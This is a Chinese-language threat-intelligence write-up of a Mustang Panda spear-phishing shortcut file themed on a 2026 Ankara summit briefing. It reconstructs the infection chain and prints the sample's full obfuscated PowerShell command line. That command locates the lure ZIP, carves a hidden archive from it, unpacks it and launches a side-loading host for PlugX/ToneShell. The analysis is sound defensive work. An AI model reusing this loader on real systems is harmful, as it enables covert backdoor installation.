# [sample] Mustang Panda 2026-06 安卡拉峰会简报 LNK（跨目录反搜父 ZIP 偏移 1029 字节切片与 CNMNSST.exe 实样）

* **攻击类型**：APT 定向鱼叉攻击 · 北约外交峰会主题 ZIP 诱饵、`cmd.exe` 链式拉起隐藏 PowerShell 反搜父归档字节偏移切片及白加黑 DLL 侧载
* **活跃时间与地区**：2026-06-23（首次捕获/归档，即诱饵主题所指「22Jun2026」峰会次日） · 归属关联 Mustang Panda（Earth Preta）针对欧洲与北约外交机构及智库目标的定向鱼叉行动 · 原文未披露具体发案数、受害单位数量与感染规模
* **涉事软件与样本**：伪装诱饵快捷方式 `MNE_Readout_Alice_Rufo_Briefing_Ankara_Summit_22Jun2026.lnk`（`2,195` 字节，图标指向 `.\akqnogpslayehbihrmxbhyha.pdf`） · 配对原始压缩归档 `MNE_Readout_Alice_Rufo_Briefing_Ankara_Summit_22Jun2026.zip` · 威胁家族 `MustangPanda (Earth Preta)` · 执行宿主的系统白程序 `C:\Windows\System32\cmd.exe`（相对路径 `..\..\..\..\..\..\..\..\..\Windows\System32\cmd.exe`）、`powershell.exe` 与原生 `tar` · 切片中间文件 `$Home\yqbm.np`（`723,456` 字节） · 解包目录及白加黑宿主 `$Home\AJ0L-GM-F4A6\CNMNSST.exe`（关联侧载载荷 `PlugX` / `ToneShell`） · SHA-256：`2e879dd65f29a3785e37e1cc4c5dfe66e61c71e7304fc9d4fd1cf70fd660fce7` · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MustangPanda_(Earth_Preta)_2e879dd65f29_2e879dd65f29a3785e37e1cc4c5dfe66e61c71e7304fc9d4fd1cf70fd660fce7.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MustangPanda_(Earth_Preta)_2e879dd65f29a378.lnk`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：北约安卡拉峰会外交简报主题鱼叉投递

* **行为序列与强迫交互**：
  1. 攻击者以「2026 年 6 月 22 日安卡拉峰会（Ankara Summit）期间法国国防部高官 Alice Rufo 外交简报」为时政热点，构造压缩包 `MNE_Readout_Alice_Rufo_Briefing_Ankara_Summit_22Jun2026.zip`，并在简报日期次日（`2026-06-23`）即向欧洲及北约外交、防务智库目标定向投放。
  2. 归档内嵌恶意快捷方式 `MNE_Readout_Alice_Rufo_Briefing_Ankara_Summit_22Jun2026.lnk`（`2,195` 字节），其 `IconLocation` 指向 `.\akqnogpslayehbihrmxbhyha.pdf`，伪装为正式外交简报附件。
* **真实诱骗原话 / 界面文案**：

> **【伪装诱饵文件名】**
> * `"MNE_Readout_Alice_Rufo_Briefing_Ankara_Summit_22Jun2026.lnk"`（“2026 年 6 月 22 日安卡拉峰会 Alice Rufo 简报纪要”）

#### 阶段 2：诱导双击快捷方式并经 `cmd.exe` 链式拉起隐藏 PowerShell

* **行为序列与强迫交互**：
  1. 受害者解压归档并双击打开伪装简报快捷方式 `MNE_Readout_Alice_Rufo_Briefing_Ankara_Summit_22Jun2026.lnk`。
  2. LNK 通过多级上级相对路径 `..\..\..\..\..\..\..\..\..\Windows\System32\cmd.exe`（即 `C:\Windows\System32\cmd.exe`）传入 `/C powershell -w h ...` 参数，以隐藏窗口方式在后台静默启动 PowerShell。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：跨目录反搜原始 ZIP 偏移 `1,029` 字节切片并经原生 `tar` 解包

* **行为序列与强迫交互**：
  1. 隐藏 PowerShell 脚本不依赖任何网络外联下载，而是在 `$Home` 目录下执行递归检索 `lS -Pa $Home -Re -in 'MNE_Readout_Alice_Rufo_Briefing_Ankara_Summit_22Jun2026.zip'`，定位受害者主机上的原始投递压缩包路径。
  2. 脚本调用 `[SyStem.IO.File]::OpenReAd($bwqi)` 读取原始 ZIP 字节流，设置偏移 `$npm=1029` 跳过前 `1,029` 字节后精准切出 `723,456` 字节隐藏归档载荷。
  3. 借助大小写混淆与拼接的 `'Writ'+'EAlLb' +'ytEs'` 方法将切片内容写入 `$Home\yqbm.np`，随即调用 Windows 原生 `tAR -xvf $Home\yqbm.np -C $Home` 解包生成子目录 `$Home\AJ0L-GM-F4A6`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 4：休眠 4 秒后启动 `CNMNSST.exe` 侧载植入远控后门

* **行为序列与强迫交互**：
  1. 解包完成后，脚本调用 `Sleep -Seconds 4` 延迟 4 秒以避开短时自动化沙箱扫描。
  2. 随后执行 `powershell $Home\AJ0L-GM-F4A6\CNMNSST.exe;`，拉起解包目录中的白程序宿主 `CNMNSST.exe`，通过 DLL 侧载加载同目录恶意动态库并植入 `PlugX` / `ToneShell` 远控后门。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **LNK 结构与完整 UTF-16LE 命令行实样取证（实样 `2e879dd6...lnk`，`2,195` 字节）**：
  * 文件头魔数为 `4c 00 00 00`（标准 Windows Shell Link Header），`RELATIVE_PATH` 指向 `..\..\..\..\..\..\..\..\..\Windows\System32\cmd.exe`（本地路径 `C:\Windows\System32\cmd.exe`），图标路径 `IconLocation` 为 `.\akqnogpslayehbihrmxbhyha.pdf`。
  * 实样内嵌完整 UTF-16LE `Arguments` 命令行如下：

```powershell
/C  powershell -w   h "; [SyStem.IO.File]::OpenReAd($bwqi);($bwqi = ((((  lS -Pa $Home -Re -in 'MNE_Readout_Alice_Rufo_Briefing_Ankara_Summit_22Jun2026.zip'))))[0].directoryname+ '\' +'MNE_Readout_Alice_Rufo_Briefing_Ankara_Summit_22Jun2026.zip');$iiokw = [SyStem.IO.File]::OpenReAd($bwqi);$yioaok='Writ'+'EAlLb' +'ytEs'; $wcolu = NeW-ObjEct byte[] $iiokw.Length; $iiokw.Read($wcolu, 0, $iiokw.Length); $iiokw.Close();$npm=1029;;;;;[SySTem.IO.FIle]::$yioaok($Home+'\\yqbm.np', $wcolu[$npm..($npm+723456-1)]);;tAR -xvf $Home\yqbm.np -C $Home;Sleep -Seconds 4; powershell $Home\AJ0L-GM-F4A6\CNMNSST.exe;
```

* **静态对抗特征**：
  * **同源跨月固化流水线**：对比一个月前（2026-05-24）的德黑兰能源主题样本 `a95e3857`，两者均采用“`$Home` 递归反搜父 ZIP → 固定偏移切片（`795` / `1029`）→ 大小写混淆拼接 `WriteAllBytes` → 原生 `tar -xvf` 解包 → `Sleep` 延时 → 拉起白加黑 `.exe`”，证实 Mustang Panda 已将该无外联切片模式固化为 2026 年外交鱼叉标准投递流水线。
  * **天然反孤立沙箱**：样本不含任何网络下载 URL；脱离原始压缩包 `MNE_Readout_...zip` 单独运行 `.lnk` 时，脚本无法获取二阶段载荷，从而有效规避单文件静态与沙箱检测。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本档案基于 MalwareBazaar 捕获实样与本地静态取证整理，关联父级事件档案 `wiki/[APT攻击] APT Campaigns/[APT] Mustang Panda（Earth Preta）外交公文ZIP与白加黑DLL侧载PlugX.md`）
* **真实下载样本**：
  * MalwareBazaar：`https://bazaar.abuse.ch/sample/2e879dd65f29a3785e37e1cc4c5dfe66e61c71e7304fc9d4fd1cf70fd660fce7/`
  * 完整 SHA-256：`2e879dd65f29a3785e37e1cc4c5dfe66e61c71e7304fc9d4fd1cf70fd660fce7`
  * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/MustangPanda_(Earth_Preta)_2e879dd65f29_2e879dd65f29a3785e37e1cc4c5dfe66e61c71e7304fc9d4fd1cf70fd660fce7.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/MustangPanda_(Earth_Preta)_2e879dd65f29a378.lnk`
  * 语料库离线归档路径：[2e879dd65f29a3785e37e1cc4c5dfe66e61c71e7304fc9d4fd1cf70fd660fce7.lnk](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/2e879dd65f29a378/2e879dd65f29a3785e37e1cc4c5dfe66e61c71e7304fc9d4fd1cf70fd660fce7.lnk)
